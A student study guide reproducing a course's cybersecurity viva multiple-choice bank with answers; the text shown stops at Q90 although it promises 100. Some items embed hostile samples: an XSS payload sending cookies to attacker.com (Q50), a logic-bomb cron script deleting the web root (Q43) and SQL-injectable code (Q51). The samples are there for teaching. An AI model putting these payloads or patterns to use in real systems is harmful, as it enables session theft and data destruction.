# Project viva MCQs: the NSCT 100-question bank, with answers

The teacher said on 2 Dec: "These are mcq used during viva of project. 10 mcq per student, 10 marks." They come from the **NSCT Cybersecurity 100 MCQs** PDF shared in the class group and on the classmate Drive. All 100 are below with the answer key from the PDF (one key error, Q64, is corrected and flagged).

**How to use:** cover the answer line, answer all 100, mark the wrong ones, and repeat those the morning of the viva. The 12 sections match the PDF. A one-page "fast facts" list is at the end.

## Key ideas the PDF opens with
- **CIA**: Confidentiality (no unauthorised disclosure), Integrity (no unauthorised modification), Availability (access when needed).
- **Least privilege**: minimum access needed. **Defense in depth**: layered controls. **Attack surface**: all possible entry points.
- **Threat** (attacker/event) exploits a **vulnerability** (weakness) to create **risk** (potential for loss).
- **AAA**: Authentication (who are you?), Authorization (what can you do?), Auditing (what did you do?).
- Compliance (e.g. PCI-DSS) is a baseline, **not** a guarantee of security.
- **CER** (crossover error rate) = where **FAR** (false acceptance) equals **FRR** (false rejection); lower is better.

Sections: Introduction & Security Principles (Q1–14), Cryptography Basics (Q15–27), Authentication & Access Control (Q28–39), Malware & Attack Techniques (Q40–49), Web Application Security (Q50–59), Network Security (Q60–67), Operating System Security (Q68–74), Secure Software Development (Q75–80), Wireless & Mobile Security (Q81–85), Security Monitoring & Auditing (Q86–90), Incident Response & Management (Q91–95), Cyber Laws & Ethics (Q96–100).

---

### Introduction & Security Principles

**Q1.** (Conceptual) An attacker launches a DDoS attack, overwhelming a server and making it unavailable to legitimate users. Which pillar of the CIA Triad has been violated?

- A) Confidentiality
- B) Integrity
- C) Availability
- D) Authentication

**Answer: C) Availability**

**Q2.** (Scenario-Based) An employee with access to the HR database is given a new role in marketing. Their old HR access is never revoked. This is a violation of:

- A) Separation of Duties
- B) Principle of Least Privilege (PoLP)
- C) Defense in Depth
- D) Auditing

**Answer: B) Principle of Least Privilege (PoLP)**

**Q3.** (Comparison) What is the difference between a Threat and a Vulnerability?

- A) A Threat is always internal; a Vulnerability is external.
- B) A Vulnerability is a weakness; a Threat is an actor or event that could exploit that weakness.
- C) A Vulnerability is a risk; a Threat is a plan.
- D) They are the same thing.

**Answer: B) A Vulnerability is a weakness; a Threat is an actor or event that could exploit that weakness.**

**Q4.** (Conceptual) The principle of "Defense in Depth" suggests that:

- A) Security should only focus on the most valuable assets.
- B) Security should be implemented in multiple layers, assuming that any single layer can fail.
- C) Only physical security is important.
- D) Once a firewall is installed, the network is secure.

**Answer: B) Security should be implemented in multiple layers, assuming that any single layer can fail.**

**Q5.** (Scenario-Based) A bank's ATM system must ensure that a withdrawal deducts the correct amount from the account balance and does not change any other data. This is a requirement for:

- A) Confidentiality
- B) Integrity
- C) Availability
- D) Non-repudiation

**Answer: B) Integrity**

**Q6.** (Code/Logic) A security analyst is looking at a server's access log. What process is being performed here? auth.log [2024-05-15] User 'admin' deleted file '/etc/config.sh' [2024-05-15] User 'guest' accessed '/home/guest/docs'

- A) Authentication
- B) Authorization
- C) Auditing
- D) Encryption

**Answer: C) Auditing**

**Q7.** (Conceptual) What does "Non-repudiation" guarantee?

- A) That the data is encrypted.
- B) That a sender cannot deny having sent a message and a receiver cannot deny having received it.
- C) That the server will always be online.
- D) That the user can change their password.

**Answer: B) That a sender cannot deny having sent a message and a receiver cannot deny having received it.**

**Q8.** (Conceptual) The sum of all points where an attacker can try to enter or extract data from a system is known as the:

- A) Threat Vector
- B) Attack Surface
- C) Security Posture
- D) Risk Exposure

**Answer: B) Attack Surface**

**Q9.** (Comparison) What is the difference between Authentication and Authorization?

- A) AuthN checks what you can do; AuthZ checks who you are.
- B) AuthN verifies your identity; AuthZ determines your access rights.
- C) AuthN is for networks; AuthZ is for applications.
- D) AuthZ happens before AuthN.

**Answer: B) AuthN verifies your identity; AuthZ determines your access rights.**

**Q10.** (Conceptual) Which of these is a form of "Social Engineering"?

- A) A DDoS attack.
- B) An attacker phoning an employee and pretending to be from IT to get their password.
- C) A SQL Injection attack.
- D) A buffer overflow.

**Answer: B) An attacker phoning an employee and pretending to be from IT to get their password.**

**Q11.** (Scenario-Based) An attacker intercepts a bank transfer and changes the destination account number. This is a violation of:

- A) Confidentiality
- B) Integrity
- C) Availability
- D) Plausible Deniability

**Answer: B) Integrity**

**Q12.** (Conceptual) In security, what is a "Zero-Day" vulnerability?

- A) A vulnerability that is very easy to fix.
- B) A vulnerability that is known to the attacker but not yet known to the vendor or the public.
- C) A vulnerability that only works on the first day of the month.
- D) A vulnerability that takes zero skill to exploit.

**Answer: B) A vulnerability that is known to the attacker but not yet known to the vendor or the public.**

**Q13.** (Conceptual) What is the purpose of an Asset Inventory in security?

- A) To count the number of employees.
- B) To know what you are trying to protect (hardware, software, data).
- C) To manage the company's finances.
- D) To test network speed.

**Answer: B) To know what you are trying to protect (hardware, software, data).**

**Q14.** (Conceptual) What is a "Man-in-the-Middle" (MITM) attack?

- A) An attack on a server's memory.
- B) An attack where the attacker secretly relays and possibly alters the communication between two parties.
- C) An attack that requires physical access to the server.
- D) A type of phishing email.

**Answer: B) An attack where the attacker secretly relays and possibly alters the communication between two parties.**


### Cryptography Basics

**Q15.** (Conceptual) What is the main advantage of Asymmetric Encryption over Symmetric Encryption?

- A) It is significantly faster.
- B) It solves the key distribution problem, as the public key can be shared openly.
- C) It uses a single key for both encryption and decryption.
- D) It cannot be broken by quantum computers.

**Answer: B) It solves the key distribution problem, as the public key can be shared openly.**

**Q16.** (Scenario-Based) An application stores user passwords in a database. What is the most secure method for this?

- A) Store them as plain text.
- B) Encrypt them with AES.
- C) Hash them with a salted, slow algorithm like bcrypt or Argon2.
- D) Encrypt them with RSA.

**Answer: C) Hash them with a salted, slow algorithm like bcrypt or Argon2.**

**Q17.** (Code/Logic) A developer is creating a Digital Signature. What is the correct sequence of operations?

- A) Encrypt the message with the recipient's public key.
- B) Hash the message, then encrypt the hash with the sender's private key.
- C) Hash the message, then encrypt the hash with the recipient's public key.
- D) Encrypt the entire message with the sender's private key.

**Answer: B) Hash the message, then encrypt the hash with the sender's private key.**

**Q18.** (Conceptual) In a Hybrid Encryption system (like TLS/SSL), how are symmetric and asymmetric keys used?

- A) Symmetric is for authentication; Asymmetric for speed.
- B) Asymmetric encryption is used to securely exchange a symmetric "session key," which is then used to encrypt the bulk data.
- C) Only Asymmetric is used.
- D) Only Symmetric is used.

**Answer: B) Asymmetric encryption is used to securely exchange a symmetric "session key," which is then used to encrypt the bulk data.**

**Q19.** (Conceptual) Which of the following is a key property of a cryptographic Hash Function?

- A) It is reversible (can be un-hashed).
- B) It is deterministic (the same input always produces the same output).
- C) It produces a variable-length output.
- D) It requires a secret key to compute.

**Answer: B) It is deterministic (the same input always produces the same output).**

**Q20.** (Code-Tracing) A system uses AES-256 for encryption. What does the "256" refer to?

- A) The number of rounds of encryption.
- B) The block size in bytes.
- C) The key size in bits.
- D) The speed of the algorithm in MB/s.

**Answer: C) The key size in bits.**

**Q21.** (Conceptual) What is a "Salt" in the context of password hashing?

- A) A seasoning for food.
- B) A random string appended to a password before hashing to prevent rainbow table attacks.
- C) The username of the user.
- D) A second, backup password.

**Answer: B) A random string appended to a password before hashing to prevent rainbow table attacks.**

**Q22.** (Scenario-Based) A user wants to verify that a downloaded software file has not been tampered with. The website provides an SHA-256 hash of the original file. What should the user do?

- A) Encrypt the downloaded file with SHA-256.
- B) Compute the SHA-256 hash of their downloaded file and compare it to the one on the website.
- C) Ignore the hash as it is for developers only.
- D) Email the hash to the company.

**Answer: B) Compute the SHA-256 hash of their downloaded file and compare it to the one on the website.**

**Q23.** (Comparison) What is the main difference between Stream Ciphers and Block Ciphers?

- A) Stream ciphers are only for video.
- B) Stream ciphers encrypt data one bit or byte at a time; Block ciphers operate on fixed-size blocks of data.
- C) Block ciphers are always faster.
- D) Stream ciphers do not use a key.

**Answer: B) Stream ciphers encrypt data one bit or byte at a time; Block ciphers operate on fixed-size blocks of data.**

**Q24.** (Conceptual) What does a Certificate Authority (CA) do?

- A) It writes encryption algorithms.
- B) It acts as a trusted third party that verifies the identity of a website and issues digital certificates (for HTTPS).
- C) It manages the DNS root servers.
- D) It sells usernames and passwords.

**Answer: B) It acts as a trusted third party that verifies the identity of a website and issues digital certificates (for HTTPS).**

**Q25.** (Conceptual) In a public key system, if Bob wants to send a confidential message to Alice, he should encrypt it with:

- A) Bob's Public Key
- B) Bob's Private Key
- C) Alice's Public Key
- D) Alice's Private Key

**Answer: C) Alice's Public Key**

**Q26.** (Conceptual) What is "Collision Resistance" in a hash function?

- A) The ability to produce the same hash for different inputs.
- B) It should be computationally infeasible to find two different inputs that produce the same hash output.
- C) The hash function is very fast.
- D) The hash output is very long.

**Answer: B) It should be computationally infeasible to find two different inputs that produce the same hash output.**

**Q27.** (Conceptual) What is Kerckhoffs's Principle?

- A) A cryptosystem should be easy to remember.
- B) A cryptosystem should be secure even if everything about the system, except the key, is public knowledge.
- C) The key should be very long.
- D) The algorithm should be patented.

**Answer: B) A cryptosystem should be secure even if everything about the system, except the key, is public knowledge.**


### Authentication & Access Control

**Q28.** (Conceptual) A user logs into a system using their fingerprint and a one-time password (OTP) sent to their mobile device. Which categories of authentication factors are being used?

- A) Something you know and something you have.
- B) Something you are and something you know.
- C) Something you are and something you have.
- D) Two instances of "something you know."

**Answer: C) Something you are and something you have.**

**Q29.** (Scenario-Based) An organization wants to implement a system where access is granted based on the user's department, the time of day, and the security level of the document. Which access control model is most suitable?

- A) Discretionary Access Control (DAC)
- B) Role-Based Access Control (RBAC)
- C) Mandatory Access Control (MAC)
- D) Attribute-Based Access Control (ABAC)

**Answer: D) Attribute-Based Access Control (ABAC)**

**Q30.** (Code-Tracing) Analyze the following logic for a login system. What is the primary security flaw in this specific implementation? auth_logic.js function checkLogin(user_input, stored_hash) { if (md5(user_input) === stored_hash) { return true; } return false; }

- A) It uses triple equals (===).
- B) It uses the MD5 hashing algorithm, which is cryptographically broken and vulnerable to collision attacks.
- C) It returns a boolean value.
- D) It compares the input to a stored hash.

**Answer: B) It uses the MD5 hashing algorithm, which is cryptographically broken and vulnerable to collision attacks.**

**Q31.** (Comparison) What is the primary difference between RBAC and DAC?

- A) DAC is only for Windows; RBAC is for Linux.
- B) In DAC, the owner of an object sets permissions; in RBAC, the administrator defines permissions based on job functions.
- C) RBAC is less secure than DAC.
- D) DAC uses biometrics; RBAC uses passwords.

**Answer: B) In DAC, the owner of an object sets permissions; in RBAC, the administrator defines permissions based on job functions.**

**Q32.** (Conceptual) In biometric systems, what does the False Acceptance Rate (FAR) measure?

- A) The percentage of authorized users who are denied access.
- B) The percentage of unauthorized users who are incorrectly granted access.
- C) The time it takes to scan a fingerprint.
- D) The number of times the system crashes.

**Answer: B) The percentage of unauthorized users who are incorrectly granted access.**

**Q33.** (Scenario-Based) A company uses a single set of credentials to allow employees to log into their email, the HR portal, and the internal wiki without re-entering their password. This is known as:

- A) Multi-factor Authentication
- B) Mandatory Access Control
- C) Single Sign-On (SSO)
- D) Identity Proofing

**Answer: C) Single Sign-On (SSO)**

**Q34.** (Calculation) A biometric vendor claims their system has a Crossover Error Rate (CER) of 0.01%. How should a security professional interpret this?

- A) The system is very slow.
- B) The system is highly accurate, as the CER represents the point where FAR and FRR are equal (the lower the CER, the better).
- C) The system will fail every 100 scans.
- D) The system is insecure.

**Answer: B) The system is highly accurate, as the CER represents the point where FAR and FRR are equal (the lower the CER, the better).**

**Q35.** (Conceptual) Which access control model is traditionally used in Military and Government settings because it relies on strict security labels and cannot be bypassed by users?

- A) RBAC
- B) DAC
- C) MAC (Mandatory Access Control)
- D) Free-Form Access

**Answer: C) MAC (Mandatory Access Control)**

**Q36.** (Scenario-Based) You want to prevent "Privilege Creep" (where users accumulate permissions over time that they no longer need). Which process is most effective?

- A) Resetting all passwords monthly.
- B) Switching to biometrics.
- C) Regular User Access Reviews and Recertification.
- D) Installing an IDS.

**Answer: C) Regular User Access Reviews and Recertification.**

**Q37.** (Code-Tracing) Analyze this JSON access policy. Which user is allowed to write to the database? policy.json { "roles": { "analyst": ["READ"], "editor": ["READ", "WRITE"] }, "users": { "alice": "analyst", "bob": "editor" } }

- A) Alice
- B) Bob
- C) Both Alice and Bob
- D) Neither

**Answer: B) Bob**

**Q38.** (Conceptual) What is Federated Identity Management?

- A) A system where everyone uses the same password.
- B) A system that allows users to use the same credentials to access resources across different organizations or domains.
- C) A backup for the local active directory.
- D) A way to encrypt identities.

**Answer: B) A system that allows users to use the same credentials to access resources across different organizations or domains.**

**Q39.** (Scenario-Based) An attacker uses a fraudulent website to intercept a user's 2FA SMS code in real-time and immediately uses it to log into the victim's real account. This demonstrates a weakness in which 2FA method?

- A) Biometrics
- B) Hardware Tokens
- C) SMS-based OTP (due to interception/phishing)
- D) Smart Cards

**Answer: C) SMS-based OTP (due to interception/phishing)**


### Malware & Attack Techniques

**Q40.** (Comparison) What is the fundamental difference between a Computer Virus and a Computer Worm?

- A) A virus is faster than a worm.
- B) A worm targets the CPU, while a virus targets the RAM.
- C) A virus requires a host program and human action to propagate, while a worm is standalone and self-replicates across networks.
- D) Viruses are only found on Windows; worms are only for Linux.

**Answer: C) A virus requires a host program and human action to propagate, while a worm is standalone and self-replicates across networks.**

**Q41.** (Scenario-Based) A user downloads what looks like a "Free Video Player," but upon installation, their browser settings are changed, and their files are slowly being sent to a remote server. This is an example of a:

- A) Logic Bomb
- B) Trojan Horse
- C) Virus
- D) Ransomware

**Answer: B) Trojan Horse**

**Q42.** (Conceptual) Which type of malware is specifically designed to grant an attacker high- level administrative access while simultaneously hiding its presence from antivirus software and the OS task manager?

- A) Adware
- B) Spyware
- C) Rootkit
- D) Macro Virus

**Answer: C) Rootkit**

**Q43.** (Code/Logic) A security analyst finds a script set to run on a server. What type of attack does this represent? cron_job.sh # Check if today is the company's 10th anniversary if [ $(date +%Y- %m-%d) == "2026-05-20" ]; then rm -rf /var/www/html/\* fi

- A) Ransomware
- B) Trojan
- C) Logic Bomb
- D) Phishing

**Answer: C) Logic Bomb**

**Q44.** (Conceptual) What is the primary function of a Command and Control (C&C) server in a Botnet?

- A) To host the antivirus updates.
- B) To send instructions to the compromised "zombie" computers to coordinate a massive attack (like a DDoS).
- C) To encrypt the attacker's hard drive.
- D) To serve as a backup for the target's data.

**Answer: B) To send instructions to the compromised "zombie" computers to coordinate a massive attack (like a DDoS).**

**Q45.** (Comparison) How does Spear Phishing differ from a standard Phishing attack?

- A) Spear phishing is only done via SMS.
- B) Standard phishing targets only high-level executives.
- C) Spear phishing is a highly targeted attack directed at a specific individual or organization, often using personal details to build trust.
- D) There is no difference.

**Answer: C) Spear phishing is a highly targeted attack directed at a specific individual or organization, often using personal details to build trust.**

**Q46.** (Scenario-Based) A user's screen suddenly locks, and a message appears stating: "Your files have been encrypted. Pay 0.5 BTC to the following address to regain access." This is:

- A) Spyware
- B) Worm
- C) Ransomware
- D) Adware

**Answer: C) Ransomware**

**Q47.** (Conceptual) An attacker uses a list of the 10,000 most commonly used passwords to try and log into an account. What is this technique called?

- A) Brute-force Attack
- B) Dictionary Attack
- C) Social Engineering
- D) Replay Attack

**Answer: B) Dictionary Attack**

**Q48.** (Conceptual) What does a Keylogger primarily target?

- A) The computer's hard drive space.
- B) Confidentiality (by capturing every keystroke, including passwords and credit card numbers).
- C) The computer's network bandwidth.
- D) Availability (by crashing the computer).

**Answer: B) Confidentiality (by capturing every keystroke, including passwords and credit card numbers).**

**Q49.** (Scenario-Based) A high-profile website is taken offline because it is flooded with millions of requests from 50,000 different IP addresses simultaneously. This is a:

- A) DoS (Denial of Service)
- B) DDoS (Distributed Denial of Service)
- C) SQL Injection
- D) Man-in-the-Middle

**Answer: B) DDoS (Distributed Denial of Service)**


### Web Application Security

**Q50.** (Scenario-Based) An attacker enters the following string into a search box: \<script\>document.location='http://attacker.com/steal? c='+document.cookie\</script\>. If the site displays this back to the user without filtering, what attack has occurred?

- A) SQL Injection
- B) Cross-Site Scripting (XSS)
- C) Cross-Site Request Forgery (CSRF)
- D) Directory Traversal

**Answer: B) Cross-Site Scripting (XSS)**

**Q51.** (Code-Tracing) Analyze this Node.js code snippet. Why is it vulnerable to SQL Injection? backend.js const query = "SELECT \* FROM users WHERE id = " + req.query.id; db.execute(query);

- A) It uses a SELECT statement.
- B) It uses string concatenation to build a query, allowing an attacker to manipulate the SQL logic via the 'id' parameter.
- C) It is missing a semicolon at the end of the query.
- D) It doesn't use the 'admin' keyword.

**Answer: B) It uses string concatenation to build a query, allowing an attacker to manipulate the SQL logic via the 'id' parameter.**

**Q52.** (Conceptual) What is the primary defense against Cross-Site Request Forgery (CSRF) attacks?

- A) Using a Firewall.
- B) Encoding all HTML output.
- C) Using unique anti-CSRF tokens for every state-changing request.
- D) Encrypting the database.

**Answer: C) Using unique anti-CSRF tokens for every state-changing request.**

**Q53.** (Scenario-Based) A user changes the URL from mysite.com/invoice/500 to mysite.com/invoice/501 and is able to see someone else's private invoice. This vulnerability is known as:

- A) Broken Authentication
- B) SQL Injection
- C) Insecure Direct Object Reference (IDOR)
- D) Cross-Site Scripting

**Answer: C) Insecure Direct Object Reference (IDOR)**

**Q54.** (Conceptual) Which HTTP header is used to prevent the browser from rendering a page inside an \<iframe\>, effectively stopping Clickjacking attacks?

- A) Strict-Transport-Security
- B) X-Frame-Options
- C) Content-Type
- D) Access-Control-Allow-Origin

**Answer: B) X-Frame-Options**

**Q55.** (Code-Tracing) To prevent XSS, a developer converts the character \< into &lt; before displaying user-provided text on a page. This process is called:

- A) Hashing
- B) Salting
- C) Output Encoding
- D) Obfuscation

**Answer: C) Output Encoding**

**Q56.** (Conceptual) What is the purpose of the Same-Origin Policy (SOP) in web browsers?

- A) To make sure all users use the same browser version.
- B) To prevent a script loaded from one origin from getting or setting properties of a document from a different origin.
- C) To force all websites to use HTTPS.
- D) To restrict the number of tabs a user can open.

**Answer: B) To prevent a script loaded from one origin from getting or setting properties of a document from a different origin.**

**Q57.** (Comparison) What is the difference between Authentication and Session Management?

- A) They are the same thing.
- B) Authentication verifies the user's identity (e.g., login); Session Management tracks the user's state across multiple requests after login.
- C) Session management is only for mobile apps.
- D) Authentication uses cookies; Session management uses passwords.

**Answer: B) Authentication verifies the user's identity (e.g., login); Session Management tracks the user's state across multiple requests after login.**

**Q58.** (Conceptual) Why is the HttpOnly flag on a cookie important for security?

- A) It makes the cookie expire faster.
- B) It prevents client-side scripts (JavaScript) from accessing the cookie, mitigating the impact of XSS attacks.
- C) It encrypts the cookie data.
- D) It only allows the cookie to be sent over HTTPS.

**Answer: B) It prevents client-side scripts (JavaScript) from accessing the cookie, mitigating the impact of XSS attacks.**

**Q59.** (Scenario-Based) An attacker discovers an application's hidden administrative URL / admin_backup_setup_hidden by guessing the name. This is an example of which OWASP category?

- A) Injection
- B) Insecure Design
- C) Security Misconfiguration
- D) Broken Access Control

**Answer: C) Security Misconfiguration**


### Network Security

**Q60.** (Conceptual) Which type of firewall is specifically designed to understand and filter traffic based on specific web-based attacks like Cross-Site Scripting (XSS) and SQL Injection?

- A) Packet Filtering Firewall
- B) Stateful Inspection Firewall
- C) Web Application Firewall (WAF)
- D) Circuit-Level Gateway

**Answer: C) Web Application Firewall (WAF)**

**Q61.** (Scenario-Based) An organization wants to connect its branch office in Karachi to its main office in Islamabad over the public internet while ensuring all data remains confidential. Which technology is required?

- A) An open Proxy server
- B) A Layer 2 Switch
- C) An IPsec VPN
- D) A VLAN

**Answer: C) An IPsec VPN**

**Q62.** (Conceptual) In a standard network architecture, where should a Public Web Server be placed to minimize risk to the internal corporate database?

- A) Directly on the internal LAN.
- B) Inside a DMZ (Demilitarized Zone).
- C) Outside the external firewall.
- D) On a private cloud with no internet access.

**Answer: B) Inside a DMZ (Demilitarized Zone).**

**Q63.** (Code/Logic) A network admin views the following firewall log entry. What is the most likely activity being performed by the source IP? firewall.log SRC: 192.168.1.50 DEST: 10.0.0.5 PORT: 21 [REJECT] SRC: 192.168.1.50 DEST: 10.0.0.5 PORT: 22 [REJECT] SRC: 192.168.1.50 DEST: 10.0.0.5 PORT: 23 [REJECT] SRC: 192.168.1.50 DEST: 10.0.0.5 PORT: 80 [ACCEPT]

- A) A successful DDoS attack.
- B) Port Scanning / Reconnaissance.
- C) A SQL Injection attempt.
- D) A VPN connection request.

**Answer: B) Port Scanning / Reconnaissance.**

**Q64.** (Conceptual) What is the primary functional difference between an IDS and an IPS?

- A) IDS is hardware; IPS is software.
- B) IDS is for external threats; IPS is for internal threats.
- C) IDS only detects and alerts on suspicious activity; IPS detects and automatically takes action to block the activity.
- D) IDS is faster than IPS.

**Answer: C) IDS only detects and alerts on suspicious activity; IPS detects and automatically takes action to block the activity.**

> Note: the PDF's answer key for this slide is a copy-paste error (it prints "B | In DAC, the owner of an object sets permissions; in RBAC...", the answer text of Q31). The correct answer is C.

**Q65.** (Scenario-Based) A company sets up a Honeypot. What is the primary purpose of this system?

- A) To host the company's production database.
- B) To act as a decoy system to lure attackers away from real assets and study their methods.
- C) To provide free Wi-Fi to guests.
- D) To speed up network routing.

**Answer: B) To act as a decoy system to lure attackers away from real assets and study their methods.**

**Q66.** (Conceptual) Why is HTTPS necessary even if a user is connected to a "Secure" corporate VPN?

- A) VPNs do not support web traffic.
- B) HTTPS makes the images load faster.
- C) The VPN only encrypts the "tunnel" to the office; the traffic leaving the office to the internet is visible if not encrypted with HTTPS.
- D) VPNs only work on Layer 2.

**Answer: C) The VPN only encrypts the "tunnel" to the office; the traffic leaving the office to the internet is visible if not encrypted with HTTPS.**

**Q67.** (Comparison) What is the difference between Unicast and Anycast from a security perspective during a DDoS attack?

- A) Unicast is safer than Anycast.
- B) Anycast allows attack traffic to be distributed across multiple global nodes, whereas Unicast directs all attack traffic to a single target.
- C) Anycast is only for local networks.
- D) Unicast uses more power.

**Answer: B) Anycast allows attack traffic to be distributed across multiple global nodes, whereas Unicast directs all attack traffic to a single target.**


### Operating System Security

**Q68.** (Conceptual) What is the primary purpose of Address Space Layout Randomization (ASLR) in modern operating systems?

- A) To make the file system faster.
- B) To make it difficult for an attacker to predict the memory address of specific system functions, hindering buffer overflow attacks.
- C) To encrypt the user's hard drive.
- D) To prevent the CPU from overheating.

**Answer: B) To make it difficult for an attacker to predict the memory address of specific system functions, hindering buffer overflow attacks.**

**Q69.** (Scenario-Based) A security engineer wants to ensure that even if a user is the "Owner" of a file, they cannot grant access to another unauthorized user. Which access control model should be implemented?

- A) Discretionary Access Control (DAC)
- B) Mandatory Access Control (MAC)
- C) Role-Based Access Control (RBAC)
- D) Identity-Based Access Control (IBAC)

**Answer: B) Mandatory Access Control (MAC)**

**Q70.** (Code-Tracing) A system administrator runs the following command on a Linux server. What is the security implication? bash - hardening $ systemctl disable telnet.socket $ systemctl stop telnet.socket

- A) It increases the encryption strength of the server.
- B) It reduces the attack surface by disabling an insecure, plaintext remote access service.
- C) It prevents the administrator from logging in via SSH.
- D) It deletes the user's password.

**Answer: B) It reduces the attack surface by disabling an insecure, plaintext remote access service.**

**Q71.** (Conceptual) What does Data Execution Prevention (DEP) do?

- A) It prevents users from deleting files.
- B) It marks certain memory regions (like the stack) as non-executable, preventing attackers from running malicious code injected into data buffers.
- C) It speeds up the execution of authorized programs.
- D) It automatically backups the OS.

**Answer: B) It marks certain memory regions (like the stack) as non-executable, preventing attackers from running malicious code injected into data buffers.**

**Q72.** (Scenario-Based) An attacker gains access to a low-privilege service account and uses a kernel vulnerability to gain "Root" access. What is this type of attack called?

- A) Cross-Site Scripting
- B) Horizontal Movement
- C) Vertical Privilege Escalation
- D) Brute Force

**Answer: C) Vertical Privilege Escalation**

**Q73.** (Conceptual) What is the role of the Trusted Platform Module (TPM) chip in OS security?

- A) To increase the CPU clock speed.
- B) To provide a hardware-based root of trust for storing cryptographic keys and ensuring system integrity (Secure Boot).
- C) To act as a secondary hard drive.
- D) To manage the internet connection.

**Answer: B) To provide a hardware-based root of trust for storing cryptographic keys and ensuring system integrity (Secure Boot).**

**Q74.** (Comparison) Compare a Standard User account with a Service Account.

- A) Standard users are for software; Service accounts are for people.
- B) Service accounts are used by automated processes and usually have no interactive login capability to reduce risk.
- C) Service accounts always have root privileges.
- D) There is no difference.

**Answer: B) Service accounts are used by automated processes and usually have no interactive login capability to reduce risk.**


### Secure Software Development

**Q75.** (Conceptual) What is the primary objective of the "Shift Left" strategy in secure software development?

- A) To move all security tasks to the left side of the data center.
- B) To outsource security testing to third-party vendors.
- C) To integrate security activities (like threat modeling and code analysis) as early as possible in the SDLC.
- D) To use only open-source software.

**Answer: C) To integrate security activities (like threat modeling and code analysis) as early as possible in the SDLC.**

**Q76.** (Code-Tracing) Which of the following C code snippets demonstrates a Secure Coding practice for string copying? secure_copy.c // Option A strcpy(dest, src); // Option B strncpy(dest, src, sizeof(dest) - 1); dest[sizeof(dest) - 1] = '\0';

- A) Option A
- B) Option B
- C) Both are equally secure.
- D) Neither is secure.

**Answer: B) Option B**

**Q77.** (Comparison) What is a major limitation of SAST (Static Analysis) compared to DAST (Dynamic Analysis)?

- A) SAST requires the program to be running.
- B) SAST often produces a high number of "False Positives" (flagging code as dangerous when it is actually safe).
- C) SAST cannot find logic errors.
- D) DAST is only for mobile apps.

**Answer: B) SAST often produces a high number of "False Positives" (flagging code as dangerous when it is actually safe).**

**Q78.** (Scenario-Based) During the Design Phase, a team creates a diagram showing how data moves through the system to identify where an attacker might intervene. This process is called:

- A) Fuzz Testing
- B) Threat Modeling
- C) Regression Testing
- D) Penetration Testing

**Answer: B) Threat Modeling**

**Q79.** (Conceptual) What is Fuzz Testing (Fuzzing)?

- A) Testing the software in a room with high humidity.
- B) An automated testing technique that involves providing invalid, unexpected, or random data as inputs to a program to find crashes or memory leaks.
- C) Reviewing the code for comments.
- D) Testing the UI with a group of users.

**Answer: B) An automated testing technique that involves providing invalid, unexpected, or random data as inputs to a program to find crashes or memory leaks.**

**Q80.** (Scenario-Based) A developer wants to ensure that a web form only accepts valid email addresses. They implement a Regular Expression check on the server. This is an example of:

- A) Output Encoding
- B) Data Masking
- C) Input Validation (Whitelisting)
- D) Cryptographic Hashing

**Answer: C) Input Validation (Whitelisting)**


### Wireless & Mobile Security

**Q81.** (Conceptual) What is the primary functional improvement of WPA3 over WPA2 regarding password security?

- A) It uses a longer password minimum.
- B) It allows for 10Gbps speeds.
- C) It replaces the PSK 4-way handshake with SAE (Simultaneous Authentication of Equals), preventing offline dictionary attacks even if the user has a weak password.
- D) It automatically encrypts every website you visit.

**Answer: C) It replaces the PSK 4-way handshake with SAE (Simultaneous Authentication of Equals), preventing offline dictionary attacks even if the user has a weak password.**

**Q82.** (Scenario-Based) An attacker sets up a Wi-Fi hotspot in a coffee shop with the same name as the legitimate one (e.g., "Starbucks_Free"). Users connect to it, and the attacker intercepts their unencrypted traffic. What is this attack called?

- A) Bluejacking
- B) Evil Twin
- C) War Driving
- D) Replay Attack

**Answer: B) Evil Twin**

**Q83.** (Conceptual) Why is Sandboxing considered a critical security feature in modern mobile operating systems (Android/iOS)?

- A) It makes the battery last longer.
- B) It ensures that each application runs in an isolated environment, preventing a malicious app from accessing the data or memory of another app.
- C) It allows apps to run faster.
- D) It prevents the user from downloading large files.

**Answer: B) It ensures that each application runs in an isolated environment, preventing a malicious app from accessing the data or memory of another app.**

**Q84.** (Scenario-Based) A corporate employee Rooted their Android phone to install a custom theme. Why would the IT department block this device from the corporate network?

- A) Rooted phones use too much bandwidth.
- B) Themes are a distraction to work.
- C) Rooting disables the built-in security protections and the OS kernel integrity, allowing malware to bypass the app sandbox and steal corporate data.
- D) Rooting a phone is illegal.

**Answer: C) Rooting disables the built-in security protections and the OS kernel integrity, allowing malware to bypass the app sandbox and steal corporate data.**

**Q85.** (Conceptual) In the context of Mobile Device Management (MDM), what is a "Remote Wipe"?

- A) Deleting the search history on the phone.
- B) A command sent over the network to a lost or stolen device that securely deletes all user data to prevent unauthorized access.
- C) Cleaning the physical screen of the device.
- D) Disconnecting the phone from the Wi-Fi.

**Answer: B) A command sent over the network to a lost or stolen device that securely deletes all user data to prevent unauthorized access.**


### Security Monitoring & Auditing

**Q86.** (Conceptual) What is the primary function of a SIEM (Security Information and Event Management) system?

- A) To encrypt all outgoing emails.
- B) To aggregate and correlate logs from multiple disparate sources to identify suspicious patterns or security incidents.
- C) To act as a primary database for user profiles.
- D) To manage the company's payroll.

**Answer: B) To aggregate and correlate logs from multiple disparate sources to identify suspicious patterns or security incidents.**

**Q87.** (Scenario-Based) A security analyst notices 5,000 failed login attempts from a single IP address within 1 minute. The SIEM triggers an alert labeled "Brute Force Attack." This is an example of:

- A) Vulnerability Scanning
- B) Real-time Monitoring and Correlation
- C) Compliance Auditing
- D) Digital Forensics

**Answer: B) Real-time Monitoring and Correlation**

**Q88.** (Comparison) How does Continuous Monitoring differ from a Vulnerability Scan?

- A) Monitoring is only for hardware; Scans are for software.
- B) Monitoring is a 24/7 process of observing behavior; a Scan is a point-in-time assessment to find known missing patches or misconfigurations.
- C) Vulnerability scans are more secure.
- D) There is no difference.

**Answer: B) Monitoring is a 24/7 process of observing behavior; a Scan is a point-in-time assessment to find known missing patches or misconfigurations.**

**Q89.** (Code/Logic) A Linux admin views the following log file. Which type of log is this? /var/log/auth.log May 20 10:00:01 server sshd[1234]: Failed password for root from 192.168.1.100 May 20 10:00:05 server sshd[1234]: Failed password for root from 192.168.1.100

- A) Application Log
- B) Network Flow Log
- C) Authentication/Security Log
- D) Kernel Log

**Answer: C) Authentication/Security Log**

**Q90.** (Conceptual) What is the goal of a Compliance Audit?

- A) To find and fix bugs in code.
- B) To verify that the organization's security controls meet specific regulatory requirements (like HIPAA or PCI-DSS).
- C) To increase the network speed.
- D) To install new antivirus software.

**Answer: B) To verify that the organization's security controls meet specific regulatory requirements (like HIPAA or PCI-DSS).**


